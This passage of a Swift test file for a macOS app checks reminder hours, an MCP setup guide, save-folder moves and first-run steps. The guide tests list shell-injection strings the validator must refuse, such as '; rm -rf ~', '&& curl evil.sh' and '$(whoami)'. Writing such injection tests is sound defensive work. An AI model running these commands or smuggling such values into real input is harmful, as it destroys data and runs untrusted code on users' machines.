    check("reminder: weekends off keeps Saturday and Sunday quiet", !due(now: at(saturday, 14), last: at(saturday, 10)) && !due(now: at(sunday, 14), last: at(sunday, 10)))
    check("reminder: weekends on lets them show", due(wk, now: at(saturday, 14), last: at(saturday, 10)) && due(wk, now: at(sunday, 14), last: at(sunday, 10)))
    check("reminder: weekends on does not lift the hours", !due(wk, now: at(saturday, 20), last: at(saturday, 10)) && !due(wk, now: at(saturday, 8), last: at(saturday, 7)))
    check("reminder: weekdays are the same with weekends on", due(wk, now: at(monday, 14), last: at(monday, 10)) && !due(wk, now: at(monday, 18), last: at(monday, 10)))
    // The pop-ups can only offer pairs that are allowed.
    check("reminder: From offers every hour before Until, and no other", Reminder.startChoices(end: 18) == Array(0...17) && Reminder.startChoices(end: 1) == [0] && Reminder.startChoices(end: 24) == Array(0...23))
    check("reminder: Until offers every hour after From, and no other", Reminder.endChoices(start: 9) == Array(10...24) && Reminder.endChoices(start: 23) == [24] && Reminder.endChoices(start: 0) == Array(1...24) && Reminder.endChoices(start: 24) == [])
    check("reminder: at the limits, a pop-up offers nothing rather than a window with no hours", Reminder.startChoices(end: 0) == [] && Reminder.startChoices(end: -5) == [] && Reminder.endChoices(start: 24) == [] && Reminder.endChoices(start: 40) == [] && Reminder.startChoices(end: 99) == Array(0...23) && Reminder.endChoices(start: -7) == Array(1...24), "\(Reminder.startChoices(end: 0)) \(Reminder.endChoices(start: 40)) \(Reminder.startChoices(end: 99)) \(Reminder.endChoices(start: -7))")
    check("reminder: any From and Until the pop-ups offer make a window that stays as chosen", (0...24).allSatisfy { e in Reminder.startChoices(end: e).allSatisfy { s in Reminder(minutes: 60, startHour: s, endHour: e).startHour == s && Reminder(minutes: 60, startHour: s, endHour: e).endHour == e } })
    check("reminder: ...and from the other side", (0...24).allSatisfy { s in Reminder.endChoices(start: s).allSatisfy { e in Reminder(minutes: 60, startHour: s, endHour: e).startHour == s && Reminder(minutes: 60, startHour: s, endHour: e).endHour == e } })
    check("reminder: every pair the two pop-ups can make is offered, once each, and no empty window", (0...23).allSatisfy { s in Reminder.endChoices(start: s).count == 24 - s } && (1...24).allSatisfy { e in Reminder.startChoices(end: e).count == e })
    check("reminder: the sample row's label and its button are not the same word", Words.reminderSample != Words.reminderShow)
    check("reminder: the choices read as 24-hour times", Words.reminderHour(9) == "09:00" && Words.reminderHour(18) == "18:00" && Words.reminderHour(0) == "00:00" && Words.reminderHour(24) == "24:00" && Words.reminderHour(6) == "06:00")

    do {   // The model keeps the choices.
        let r = Rig(); defer { r.cleanup() }
        check("reminder: hours start at 09:00 to 18:00 and weekends off", r.model.reminder.startHour == 9 && r.model.reminder.endHour == 18 && !r.model.reminder.weekends)
        check("reminder: Settings sets the hours and keeps them", r.model.setReminderHours(start: 8, end: 20) && r.model.reminder.startHour == 8 && r.model.reminder.endHour == 20 && r.defaults.integer(forKey: "reminderStart") == 8 && r.defaults.integer(forKey: "reminderEnd") == 20)
        check("reminder: an empty window is refused and nothing changes", !r.model.setReminderHours(start: 15, end: 15) && !r.model.setReminderHours(start: 16, end: 10) && r.model.reminder.startHour == 8 && r.model.reminder.endHour == 20)
        check("reminder: an hour outside the day is refused", !r.model.setReminderHours(start: -1, end: 10) && !r.model.setReminderHours(start: 10, end: 25) && !r.model.setReminderHours(start: 24, end: 24) && r.model.reminder.startHour == 8 && r.model.reminder.endHour == 20)
        check("reminder: the whole day can be chosen", r.model.setReminderHours(start: 0, end: 24) && r.model.reminder.startHour == 0 && r.model.reminder.endHour == 24)
        do { let again = Rig(root: r.root, suite: r.suite); defer { again.cleanup() }
            check("reminder: ...and it is kept across a relaunch", again.model.reminder.startHour == 0 && again.model.reminder.endHour == 24, "\(again.model.reminder)") }
        _ = r.model.setReminderHours(start: 8, end: 20)
        r.model.setReminderWeekends(true)
        check("reminder: weekends are kept", r.model.reminder.weekends && r.defaults.bool(forKey: "reminderWeekends"))
        r.model.setReminder(minutes: 60); r.model.setReminder(minutes: 0); r.model.setReminder(minutes: 120)
        check("reminder: turning it off and on keeps the hours and weekends", r.model.reminder.minutes == 120 && r.model.reminder.startHour == 8 && r.model.reminder.endHour == 20 && r.model.reminder.weekends)
        check("reminder: setting the hours while it is off leaves it off and starts no timer", { let q = Rig(); defer { q.cleanup() }; _ = q.model.setReminderHours(start: 7, end: 19); q.model.setReminderWeekends(true); return !q.model.reminder.isOn && q.sched.pending["reminder"] == nil }())
        let again = Rig(root: r.root, suite: r.suite); defer { again.cleanup() }
        check("reminder: hours and weekends survive a relaunch", again.model.reminder == Reminder(minutes: 120, startHour: 8, endHour: 20, weekends: true), "\(again.model.reminder)")
    }
    do {   // A hand-edited preference cannot give an empty window or fire at 3 in the morning.
        let r = Rig(); defer { r.cleanup() }
        r.defaults.set(60, forKey: "reminderMinutes"); r.defaults.set(20, forKey: "reminderStart"); r.defaults.set(4, forKey: "reminderEnd")
        let again = Rig(root: r.root, suite: r.suite); defer { again.cleanup() }
        check("reminder: a damaged hours preference falls back to 09:00 to 18:00", again.model.reminder.startHour == 9 && again.model.reminder.endHour == 18 && again.model.reminder.minutes == 60, "\(again.model.reminder)")
    }
    do {   // A saved evening window makes the real nudge fire in the evening.
        let r = Rig(); defer { r.cleanup() }
        saveOne(r, at(monday, 18)); r.model.now = { at(monday, 19, 30) }; r.model.setReminder(minutes: 60)
        r.model.checkReminder()
        check("reminder: at 19:30 the default hours stay quiet", r.model.view == .collapsed)
        _ = r.model.setReminderHours(start: 9, end: 21); r.model.checkReminder()
        check("reminder: after Until moves to 21:00 the same moment shows", r.model.view == .reminder(90), "\(r.model.view)")
    }
    do {   // The sample.
        let r = Rig(); defer { r.cleanup() }
        r.model.setReminder(minutes: 60)
        check("sample: with nothing saved it says the chosen interval", r.model.showReminderSample() && r.model.view == .reminder(60), "\(r.model.view)")
        r.model.dismissReminder()
        saveOne(r, at(saturday, 14)); r.model.now = { at(saturday, 16, 30) }
        check("sample: it shows on a Saturday outside the hours, because the person asked", r.model.showReminderSample() && r.model.view == .reminder(150), "\(r.model.view)")
        check("sample: it goes away by itself like the real one", r.sched.pending["error"]?.0 == NoteRules.errorSeconds)
    }
    do {
        let r = Rig(); defer { r.cleanup() }
        saveOne(r, at(monday, 10)); r.model.now = { at(monday, 12) }; r.model.setReminder(minutes: 60)
        _ = r.model.showReminderSample(); r.model.dismissReminder()
        check("sample: Dismiss closes it", r.model.view == .collapsed)
        r.model.checkReminder()
        check("sample: its Dismiss does not silence the real reminder for the day", r.model.view == .reminder(120), "\(r.model.view)")
        r.model.dismissReminder(); r.model.now = { at(monday, 15) }; r.model.checkReminder()
        check("sample: a real Dismiss after it still does", r.model.view == .collapsed, "\(r.model.view)")
    }
    do {
        let r = Rig(); defer { r.cleanup() }
        saveOne(r, at(monday, 10)); r.model.now = { at(monday, 12) }; r.model.setReminder(minutes: 60)
        _ = r.model.showReminderSample(); r.sched.fire("error")
        check("sample: when it closes by itself the real nudge is still to come", r.model.view == .collapsed)
        r.model.checkReminder()
        check("sample: ...and it does not count as the nudge of this interval", r.model.view == .reminder(120), "\(r.model.view)")
        r.model.dismissReminder(); r.model.now = { at(monday, 16) }; r.model.checkReminder()
        check("sample: its flag is cleared, so this real Dismiss keeps the day quiet", r.model.view == .collapsed, "\(r.model.view)")
    }
    do {   // The sample never covers what the person is doing.
        for busy in [IslandView.card, .panel, .selecting, .error(.screenOff)] {
            let r = Rig(); defer { r.cleanup() }
            r.model.setReminder(minutes: 60); r.model.show(busy)
            check("sample: it does not replace \(busy)", !r.model.showReminderSample() && r.model.view == busy, "\(r.model.view)")
        }
        let r = Rig(); defer { r.cleanup() }
        r.model.setReminder(minutes: 60); r.model.show(.confirm("Copied")); r.model.showReminderSample()
        check("sample: it may follow a short confirmation", r.model.view != .confirm("Copied"))
    }
    do {   // Turning the reminder off closes a nudge that is showing, a sample too.
        let r = Rig(); defer { r.cleanup() }
        r.model.setReminder(minutes: 60); _ = r.model.showReminderSample(); r.model.setReminder(minutes: 0)
        check("sample: turning the reminder off closes it", r.model.view == .collapsed && r.sched.pending["reminder"] == nil, "\(r.model.view)")
    }
    do {   // The words.
        check("reminder: the line and the words pass the banned words and the budget", [Words.reminderLine(240), Words.reminderDo, Words.setReminder, Words.reminderFrom, Words.reminderUntil, Words.reminderWeekends, Words.reminderSample, Words.reminderShow].allSatisfy { Words.everyString.contains($0) } && Words.budgets.contains { $0.state.hasPrefix("reminder, in the island") })
        check("reminder: the line reads as a sentence", Words.reminderLine(45) == "45 minutes since your last save." && Words.reminderLine(150) == "3 hours since your last save.", "\(Words.reminderLine(150))")
        check("reminder: the choices read as words", Reminder.choices.map(Words.reminderChoice) == ["30 minutes", "1 hour", "2 hours"], "\(Reminder.choices.map(Words.reminderChoice))")
        check("reminder: there is no Snooze anywhere in the words", !Words.everyString.contains { $0.lowercased().contains("snooze") })
    }
}

// ---------- The MCP guide (owner, 2026-12-09) ----------
// The text that reaches the clipboard comes from AgentSetup, whose header names the source of each shape. The custom path writes a command
// the person pastes into a terminal, so the checks lean hardest on what it refuses.
@MainActor func mcpGuideChecks(_ report: @escaping (String, Bool, String) -> Void) {
    func check(_ name: String, _ ok: @autoclosure () -> Bool, _ detail: @autoclosure () -> String = "") { report(name, ok(), detail()) }
    typealias C = AgentSetup.Custom

    // Names
    check("guide: a plain name is kept", C.cleanName("notion") == "notion" && C.cleanName("my-server_2") == "my-server_2")
    check("guide: a name is lower case and spaces become dashes", C.cleanName("  My Server  ") == "my-server", "\(String(describing: C.cleanName("  My Server  ")))")
    check("guide: shell characters in a name become dashes, never survive", ["a;b", "a b", "a&&b", "a$(x)", "a`x`", "a|b", "a>b", "a\"b", "a'b", "a\\b", "../b"].allSatisfy { n in
        guard let c = C.cleanName(n) else { return false }
        return c.allSatisfy { $0.isLetter || $0.isNumber || $0 == "-" || $0 == "_" }
    })
    check("guide: an empty name, or one with nothing usable, is refused", C.cleanName("") == nil && C.cleanName("   ") == nil && C.cleanName(";;;") == nil && C.cleanName("---") == nil)
    check("guide: a name is cut at 40", (C.cleanName(String(repeating: "a", count: 200))?.count ?? 0) == 40)
    check("guide: letters outside a to z do not pass as letters", C.cleanName("café") == "caf" && C.cleanName("日本語") == nil, "\(String(describing: C.cleanName("café")))")

    // Addresses
    check("guide: an https address is kept as typed", C.cleanURL("https://mcp.notion.com/mcp") == "https://mcp.notion.com/mcp")
    check("guide: surrounding space is trimmed", C.cleanURL("  https://example.com/mcp \n") == "https://example.com/mcp")
    check("guide: a query string and a port are fine", C.cleanURL("https://example.com:8443/mcp?x=1") == "https://example.com:8443/mcp?x=1")
    check("guide: http is allowed only for this Mac", C.cleanURL("http://127.0.0.1:3845/mcp") != nil && C.cleanURL("http://localhost:3000/mcp") != nil && C.cleanURL("http://example.com/mcp") == nil)
    check("guide: other schemes are refused", ["ftp://example.com/x", "file:///etc/passwd", "javascript:alert(1)", "data:text/plain,hi", "ssh://example.com", "//example.com/mcp", "example.com/mcp"].allSatisfy { C.cleanURL($0) == nil })
    // The ones that could run a second command when pasted into Terminal, or break out of a JSON string.
    let attacks = ["https://x.com/mcp; rm -rf ~", "https://x.com/mcp && curl evil.sh", "https://x.com/mcp | sh", "https://x.com/$(whoami)", "https://x.com/`id`",
                   "https://x.com/mcp\" --header \"X: y", "https://x.com/mcp' ; ls '", "https://x.com/mcp\nrm -rf ~", "https://x.com/a b", "https://x.com/mcp > file",
                   "https://x.com/mcp < file", "https://x.com/{a}", "https://x.com/mcp\\", "https://x.com/mcp#frag", "https://x.com/*", "https://x.com/mcp\t--x", "https://x.com/mcp!"]
    check("guide: no address with a shell character or a quote is accepted", attacks.allSatisfy { C.cleanURL($0) == nil }, "\(attacks.filter { C.cleanURL($0) != nil })")
    // Each refused character on its own, with no space beside it. A space is refused too, so a test string that holds one would pass even if
    // the character under test were allowed (the first version of these checks had that hole, found by removing the semicolon).
    let refusedCharacters = Array(" \t\r\n\"'`\\$;&|<>(){}*!#")
    check("guide: every refused character is refused on its own", refusedCharacters.allSatisfy { C.cleanURL("https://x.com/mcp\($0)ls") == nil }, "\(refusedCharacters.filter { C.cleanURL("https://x.com/mcp\($0)ls") != nil })")
    check("guide: ...in the host too", refusedCharacters.allSatisfy { C.cleanURL("https://x\($0)y.com/mcp") == nil })
    check("guide: and the ordinary punctuation of a real address is not refused", ["https://a.com/b-c_d.e/f", "https://a.com/mcp?x=1&y=2".replacingOccurrences(of: "&", with: "%26"), "https://a.com/%7Euser", "https://a.com:8080/p", "https://a.b.c.com/x/y/z"].allSatisfy { C.cleanURL($0) != nil })
    check("guide: an address with no host is refused", C.cleanURL("https://") == nil && C.cleanURL("https:///mcp") == nil && C.cleanURL("") == nil && C.cleanURL("   ") == nil)
    check("guide: an address over 300 characters is refused", C.cleanURL("https://example.com/" + String(repeating: "a", count: 300)) == nil)

    // The text per agent
    check("guide: Claude Code is `claude mcp add --transport http <name> <url>`", C.text(agent: "Claude Code", name: "notion", url: "https://mcp.notion.com/mcp") == "claude mcp add --transport http notion https://mcp.notion.com/mcp")
    func json(_ s: String?) -> [String: Any]? { s.flatMap { $0.data(using: .utf8) }.flatMap { try? JSONSerialization.jsonObject(with: $0) as? [String: Any] } }
    let cur = json(C.text(agent: "Cursor", name: "notion", url: "https://mcp.notion.com/mcp"))
    check("guide: Cursor is valid JSON, mcpServers.<name>.url", ((cur?["mcpServers"] as? [String: Any])?["notion"] as? [String: Any])?["url"] as? String == "https://mcp.notion.com/mcp", "\(String(describing: cur))")
    let vs = json(C.text(agent: "VS Code", name: "notion", url: "https://mcp.notion.com/mcp"))
    let vsServer = (vs?["servers"] as? [String: Any])?["notion"] as? [String: Any]
    check("guide: VS Code is valid JSON, servers.<name> with url and type http, and inputs", vsServer?["url"] as? String == "https://mcp.notion.com/mcp" && vsServer?["type"] as? String == "http" && (vs?["inputs"] as? [Any])?.isEmpty == true, "\(String(describing: vs))")
    check("guide: Codex has no generic text, because its syntax was not read", C.text(agent: "Codex", name: "x", url: "https://x.com/mcp") == nil && !C.agents.contains("Codex"))
    check("guide: an agent that is not listed gets nothing", C.text(agent: "Nobody", name: "x", url: "https://x.com/mcp") == nil)
    check("guide: a refused name or address gives no text for any agent", C.agents.allSatisfy { C.text(agent: $0, name: ";;", url: "https://x.com/mcp") == nil && C.text(agent: $0, name: "x", url: "https://x.com/mcp; ls") == nil })
    // A hostile name or address can never reach the output, for any agent.
    check("guide: an attack in the address never appears in any output", C.agents.allSatisfy { a in attacks.allSatisfy { C.text(agent: a, name: "ok", url: $0) == nil } })
    check("guide: a hostile name is cleaned, so the command stays one command", { let t = C.text(agent: "Claude Code", name: "x; rm -rf ~", url: "https://x.com/mcp") ?? ""; return !t.contains(";") && !t.contains("\n") && t.hasPrefix("claude mcp add --transport http ") }(), C.text(agent: "Claude Code", name: "x; rm -rf ~", url: "https://x.com/mcp") ?? "nil")
    check("guide: a Claude Code command is one line", C.text(agent: "Claude Code", name: "notion", url: "https://mcp.notion.com/mcp")?.contains("\n") == false)

    // The guide's state
    do {
        let r = Rig(); defer { r.cleanup() }
        let g = McpGuideState(model: r.model)
        check("guide: it opens on Figma and Claude Code", g.tab == .figma && g.agent == "Claude Code")
        check("guide: Figma steps for a terminal agent: copy, paste in Terminal, sign in", g.figmaSteps == ["Copy", "Paste in Terminal", "Then sign in to Figma."], "\(g.figmaSteps)")
        g.agent = "Cursor"
        check("guide: Cursor has no confirmed file, so the paste step names none", g.figmaSteps == ["Copy", "Then sign in to Figma."], "\(g.figmaSteps)")
        g.agent = "VS Code"
        check("guide: VS Code names mcp.json", g.figmaSteps.contains("Paste in mcp.json"), "\(g.figmaSteps)")
        g.agent = "Codex"; g.copyFigma()
        check("guide: Copy writes that agent's text and nothing else", r.clip.writes == ["codex mcp add figma --url https://mcp.figma.com/mcp"], "\(r.clip.writes)")
        check("guide: the island says which agent it was for", r.model.view == .confirm("Copied for Codex"), "\(r.model.view)")
        check("guide: it never reads the clipboard (AGENTS.md)", r.clip.reads == 0)
        // Another server
        g.tab = .other
        check("guide: nothing to copy while the fields are empty, and no complaint yet", g.customText == nil && g.addressProblem == nil && g.nameProblem == nil)
        g.name = "Notion"; g.address = "https://mcp.notion.com/mcp"
        check("guide: a valid pair gives text", g.customText == "claude mcp add --transport http notion https://mcp.notion.com/mcp", "\(String(describing: g.customText))")
        let before = r.clip.writes.count
        g.copyCustom()
        check("guide: Copy writes it and names the agent", r.clip.writes.count == before + 1 && r.clip.writes.last == g.customText && r.model.view == .confirm("Copied for Claude Code"), "\(r.model.view)")
        g.address = "https://x.com/mcp; rm -rf ~"
        check("guide: a bad address shows a reason and gives nothing to copy", g.addressProblem == Words.guideBadAddress && g.customText == nil)
        let w = r.clip.writes.count; g.copyCustom()
        check("guide: Copy with a bad address writes nothing", r.clip.writes.count == w)
        g.address = "https://x.com/mcp"; g.name = ";;;"
        check("guide: a bad name shows a reason and gives nothing to copy", g.nameProblem == Words.guideBadName && g.customText == nil)
    }
    do {   // Settings opens and closes it
        let r = Rig(); defer { r.cleanup() }
        let st = SettingsState(model: r.model, recorder: FakeRecorder())
        check("guide: it is closed until the button is pressed", st.guide == nil)
        st.openGuide(); check("guide: Guide opens it", st.guide != nil)
        st.guide?.name = "kept"; st.closeGuide(); st.openGuide()
        check("guide: it starts fresh each time", st.guide?.name == "" && st.guide?.tab == .figma)
    }
    // The words
    do {
        let strings = [Words.setGuide, Words.guideTitle, Words.guideFigma, Words.guideOther, Words.guideStepCopy, Words.guideStepPaste, Words.guideStepSignIn, Words.guideName, Words.guideAddress, Words.guideBadAddress, Words.guideBadName, Words.guideNoShape]
        check("guide: every fixed word is held to the banned list", strings.allSatisfy { Words.everyString.contains($0) })
        check("guide: both screens are counted states", Words.budgets.contains { $0.state.hasPrefix("settings, the MCP guide, Figma") } && Words.budgets.contains { $0.state.hasPrefix("settings, the MCP guide, another server") })
        func words(_ s: String) -> Int { s.split(whereSeparator: { !($0.isLetter || $0.isNumber || $0 == "#" || $0 == "'" || $0 == "’") }).count }
        check("guide: an error is 12 to 20 words, or short and plain", [Words.guideBadAddress, Words.guideBadName].allSatisfy { words($0) <= 20 }, "\(words(Words.guideBadAddress)) \(words(Words.guideBadName))")
    }
}

// ---------- The save folder flow in Settings (owner, 2026-12-09: "a way to choose the location to save the things locally") ----------
// The rules of moving and relocating are in PRDChecks (5.15). These drive the buttons: Change, Use default, and the question that follows.
// The picker is a closure, so no panel opens.
@MainActor func saveFolderFlowChecks(_ report: @escaping (String, Bool, String) -> Void) async {
    func check(_ name: String, _ ok: @autoclosure () -> Bool, _ detail: @autoclosure () -> String = "") { report(name, ok(), detail()) }
    let fm = FileManager.default
    func tmp(_ tag: String) -> URL { URL(fileURLWithPath: NSTemporaryDirectory()).appendingPathComponent("annote-flow-\(tag)-\(UUID().uuidString)") }

    do {   // Cancelling the picker changes nothing.
        let r = Rig(); defer { r.cleanup() }
        let st = SettingsState(model: r.model, recorder: FakeRecorder()); st.pickFolder = { nil }
        st.chooseSaveFolder()
        check("folder flow: cancelling the picker changes nothing and asks nothing", st.pendingMove == nil && r.model.saveFolder.path == r.root.path && r.defaults.string(forKey: Vault.saveFolderKey) == nil)
    }
    do {   // A folder while saved files exist: it asks, naming the folder, and nothing moves yet.
        let r = Rig(); defer { r.cleanup() }
        await r.model.hotkeyPressed(); await r.settle(); r.model.closeCard(.save)
        let dest = tmp("ask"); defer { try? fm.removeItem(at: dest) }
        let st = SettingsState(model: r.model, recorder: FakeRecorder()); st.pickFolder = { dest }
        st.chooseSaveFolder()
        check("folder flow: with saved files it asks before using the folder", st.pendingMove == dest && r.model.saveFolder.path == r.root.path)
        check("folder flow: the question names the folder that was picked", st.pendingFolderName == dest.lastPathComponent && Words.Library.moveAskFolder(dest.lastPathComponent).contains(dest.lastPathComponent))
        check("folder flow: asking moved nothing and kept the old log", fm.fileExists(atPath: r.root.appendingPathComponent("my-project/project.json").path) && !fm.fileExists(atPath: dest.path))
        st.pendingMove = nil
        check("folder flow: Cancel leaves everything as it was", r.model.saveFolder.path == r.root.path && r.model.items.count == 1)
        st.chooseSaveFolder(); st.finishFolderChange(move: true)
        check("folder flow: Move files moves the log to the folder", r.model.saveFolder.path == dest.standardizedFileURL.path && r.model.items.count == 1 && fm.fileExists(atPath: dest.appendingPathComponent("my-project/project.json").path) && !fm.fileExists(atPath: r.root.appendingPathComponent("my-project").path))
        check("folder flow: the question is gone after the answer", st.pendingMove == nil)
        check("folder flow: Use default is offered once the folder is not the default", st.canUseDefaultFolder)
    }
    do {   // Leave them.
        let r = Rig(); defer { r.cleanup() }
        await r.model.hotkeyPressed(); await r.settle(); r.model.closeCard(.save)
        let dest = tmp("leave"); defer { try? fm.removeItem(at: dest) }
        let st = SettingsState(model: r.model, recorder: FakeRecorder()); st.pickFolder = { dest }
        st.chooseSaveFolder(); st.finishFolderChange(move: false)
        check("folder flow: Leave them uses the folder and keeps the old files where they were", r.model.saveFolder.path == dest.standardizedFileURL.path && fm.fileExists(atPath: r.root.appendingPathComponent("my-project/project.json").path) && r.model.items.isEmpty)
        check("folder flow: the project name shown in Settings follows the new folder", st.projectName == r.model.activeName && !st.projectName.isEmpty, st.projectName)
    }
    do {   // Nothing saved yet: no question.
        let r = Rig(); defer { r.cleanup() }
        try? fm.removeItem(at: r.root.appendingPathComponent("my-project")); try? fm.removeItem(at: r.root.appendingPathComponent("vault.json")); r.model.reload()
        let dest = tmp("empty"); defer { try? fm.removeItem(at: dest) }
        let st = SettingsState(model: r.model, recorder: FakeRecorder()); st.pickFolder = { dest }
        st.chooseSaveFolder()
        check("folder flow: a log with nothing in it switches at once, with no question", st.pendingMove == nil && r.model.saveFolder.path == dest.standardizedFileURL.path, "\(String(describing: st.pendingMove))")
        check("folder flow: ...and the project name shown follows", st.projectName == r.model.activeName && !st.projectName.isEmpty, st.projectName)
    }
    do {   // Choosing the folder already in use asks nothing and moves nothing.
        let r = Rig(); defer { r.cleanup() }
        await r.model.hotkeyPressed(); await r.settle(); r.model.closeCard(.save)
        let st = SettingsState(model: r.model, recorder: FakeRecorder()); st.pickFolder = { r.root }
        st.chooseSaveFolder()
        check("folder flow: picking the folder already in use asks nothing", st.pendingMove == nil && r.model.saveFolder.path == r.root.path && r.model.items.count == 1)
        st.pickFolder = { r.root.appendingPathComponent("../\(r.root.lastPathComponent)") }; st.chooseSaveFolder()
        check("folder flow: ...even when it is spelled another way", st.pendingMove == nil && r.model.items.count == 1)
    }
    do {   // Use default. The vault is pointed at ~/Annote in memory only: nothing is read or written there.
        let r = Rig(); defer { r.cleanup() }
        let st = SettingsState(model: r.model, recorder: FakeRecorder())
        check("folder flow: the default is ~/Annote", Vault.defaultRoot.path == fm.homeDirectoryForCurrentUser.appendingPathComponent("Annote").path)
        check("folder flow: Use default is offered when the folder is not ~/Annote", st.canUseDefaultFolder)
        r.model.vault.relocate(to: Vault.defaultRoot)
        check("folder flow: ...and not offered when it already is", !st.canUseDefaultFolder)
        r.model.vault.relocate(to: r.root)
        check("folder flow: ...and offered again once it is not", st.canUseDefaultFolder)
    }
    do {   // Use default routes through the same question, and never touches ~/Annote when the answer is Cancel.
        let r = Rig(); defer { r.cleanup() }
        await r.model.hotkeyPressed(); await r.settle(); r.model.closeCard(.save)
        let st = SettingsState(model: r.model, recorder: FakeRecorder())
        let homeHad = fm.fileExists(atPath: Vault.defaultRoot.path)
        st.useDefaultFolder()
        check("folder flow: Use default asks first when there are saved files", st.pendingMove?.standardizedFileURL.path == Vault.defaultRoot.standardizedFileURL.path && r.model.saveFolder.path == r.root.path, "\(String(describing: st.pendingMove))")
        st.pendingMove = nil
        check("folder flow: Cancel after Use default leaves ~/Annote as it was", fm.fileExists(atPath: Vault.defaultRoot.path) == homeHad && r.model.saveFolder.path == r.root.path)
    }
    do {   // A missing folder says so and the way out is a folder that works.
        let r = Rig(); defer { r.cleanup() }
        let ghost = URL(fileURLWithPath: "/Volumes/annote-no-such-drive-\(UUID().uuidString)/Annote")
        r.model.vault.relocate(to: ghost)
        let dest = tmp("rescue"); defer { try? fm.removeItem(at: dest) }
        let st = SettingsState(model: r.model, recorder: FakeRecorder()); st.pickFolder = { dest }
        check("folder flow: a missing folder is reported", r.model.saveFolderMissing)
        st.chooseSaveFolder()
        check("folder flow: choosing another folder gets out of it", !r.model.saveFolderMissing && r.model.saveFolder.path == dest.standardizedFileURL.path, "\(r.model.saveFolder.path)")
    }
    do {   // The words.
        let l = Words.Library.moveAskFolder("My Designs")
        check("folder flow: the question is a sentence with the folder in it", l == "Use My Designs? Move the saved files there?", l)
        check("folder flow: the new words pass the banned words and the budget", Words.everyString.contains(Words.Library.useDefault) && Words.count(l) <= 12, "\(Words.count(l))")
    }
}


// ---------- first run: welcome, permissions, try it (owner, 2026-12-12) ----------
/// Drives `FirstRunFlow` against the fake services: no window, no keyboard, no Screen Recording, no microphone. What these cannot show is
/// whether the real prompts appear and whether a grant needs a relaunch. That stays unverified until a person drives it.
@MainActor func firstRunFlowChecks(_ report: @escaping (String, Bool, String) -> Void) async {
    func ok(_ n: String, _ c: Bool, _ d: String = "") { report("first run flow: " + n, c, d) }
    func fresh() -> (Rig, FirstRunFlow, () -> Int) {
        let r = Rig()
        var closes = 0
        let f = FirstRunFlow(model: r.model)
        f.closeWindow = { closes += 1 }
        return (r, f, { closes })
    }
    /// The welcome's button, then the permissions step's Continue: the person is on the try step.
    func toTry(_ f: FirstRunFlow) { f.begin(); f.next() }
    /// The hotkey, then the card's Return. `note` empty is Esc: the item stays with "No note".
    func save(_ r: Rig, note: String = "", skip: Bool = false) async {
        r.model.hotkeyPressed(); await r.settle()
        r.model.draft = note
        r.model.closeCard(skip ? .skip : .save)
    }

    // step logic
    do {
        let names = ["My project"]
        ok("a fresh vault opens at the welcome", FirstRun.stepAtLaunch(projectNames: names, itemCount: 0, done: false, saved: nil, granted: true) == .welcome)
        ok("a quit at the permissions step resumes there, not at the video", FirstRun.stepAtLaunch(projectNames: names, itemCount: 0, done: false, saved: .allow, granted: true) == .allow)
        ok("a step kept by an older version (the name) goes to the permissions step", FirstRun.stepAtLaunch(projectNames: names, itemCount: 0, done: false, saved: .name, granted: true) == .allow)
        ok("a retired name step is not first run once the vault is used", FirstRun.stepAtLaunch(projectNames: names, itemCount: 2, done: false, saved: .name, granted: true) == nil)
        ok("a retired name step is not first run once the project is renamed", FirstRun.stepAtLaunch(projectNames: ["Harbor"], itemCount: 0, done: false, saved: .name, granted: true) == nil)
        ok("done wins over the welcome", FirstRun.stepAtLaunch(projectNames: names, itemCount: 0, done: true, saved: nil, granted: true) == nil)
        ok("the welcome window is the large one", FirstRun.size(for: .welcome).width > FirstRun.size(for: .allow).width && FirstRun.size(for: .welcome).height > FirstRun.size(for: .allow).height)
        ok("the permissions and try steps share one width", FirstRun.size(for: .allow).width == FirstRun.size(for: .tryIt).width)
        ok("the permissions step is taller, for its two rows", FirstRun.size(for: .allow).height > FirstRun.size(for: .tryIt).height)
        ok("a quit at the try step resumes there", FirstRun.stepAtLaunch(projectNames: names, itemCount: 0, done: false, saved: .tryIt, granted: true) == .tryIt)
        ok("a quit at the try step with Screen Recording lost goes back to the permissions step", FirstRun.stepAtLaunch(projectNames: names, itemCount: 0, done: false, saved: .tryIt, granted: false) == .allow)
        ok("the permissions step is over once anything is saved", FirstRun.stepAtLaunch(projectNames: names, itemCount: 1, done: false, saved: .allow, granted: false) == nil)
        ok("the try step is over once anything is saved", FirstRun.stepAtLaunch(projectNames: names, itemCount: 1, done: false, saved: .tryIt, granted: true) == nil)
        ok("done wins over a remembered step", FirstRun.stepAtLaunch(projectNames: names, itemCount: 0, done: true, saved: .allow, granted: false) == nil)
        ok("an existing user with a renamed project never sees it", FirstRun.stepAtLaunch(projectNames: ["Harbor"], itemCount: 40, done: false, saved: nil, granted: true) == nil)
        ok("a renamed project and no saved step is not first run", FirstRun.stepAtLaunch(projectNames: ["Harbor"], itemCount: 0, done: false, saved: nil, granted: true) == nil)
        ok("a missing grant does not skip the welcome", FirstRun.stepAtLaunch(projectNames: names, itemCount: 0, done: false, saved: nil, granted: false) == .welcome)
    }
    // the welcome, then the permissions step. There is no name step and nothing is renamed.
    do {
        let r = Rig(); defer { r.cleanup() }
        var closes = 0, sizes: [FirstRun.Step] = []
        let f = FirstRunFlow(model: r.model, step: .welcome)
        f.closeWindow = { closes += 1 }; f.stepChanged = { sizes.append($0) }
        ok("the welcome starts at the welcome", f.step == .welcome && !f.finished)
        f.next()
        ok("Continue does nothing on the welcome", f.step == .welcome)
        f.begin()
        ok("Get started goes to the permissions step", f.step == .allow && !f.finished && closes == 0, "\(f.step)")
        ok("Get started renames nothing: the project stays My project", r.model.activeName == "My project", r.model.activeName)
        ok("the permissions step is remembered, so a quit does not replay the video", r.defaults.string(forKey: FirstRun.stepKey) == "allow")
        ok("the real model resumes there", FirstRun.stepAtLaunch(r.model) == .allow)
        ok("the window was told about the change once", sizes == [.allow], "\(sizes)")
        f.begin()
        ok("Get started twice does nothing more", f.step == .allow && sizes == [.allow])
        f.next()
        ok("Continue goes to the try step", f.step == .tryIt && sizes == [.allow, .tryIt], "\(sizes)")
        ok("the try step is remembered", r.defaults.string(forKey: FirstRun.stepKey) == "tryIt")
        ok("first run is not done yet", !f.finished && !r.defaults.bool(forKey: FirstRun.doneKey))
    }
    do {
        // Esc and the close button on the welcome end first run for good and save nothing.
        let r = Rig(); defer { r.cleanup() }
        var closes = 0
        let f = FirstRunFlow(model: r.model, step: .welcome)
        f.closeWindow = { closes += 1 }
        f.skip()
        ok("Esc on the welcome ends first run", f.finished && r.defaults.bool(forKey: FirstRun.doneKey) && closes == 1)
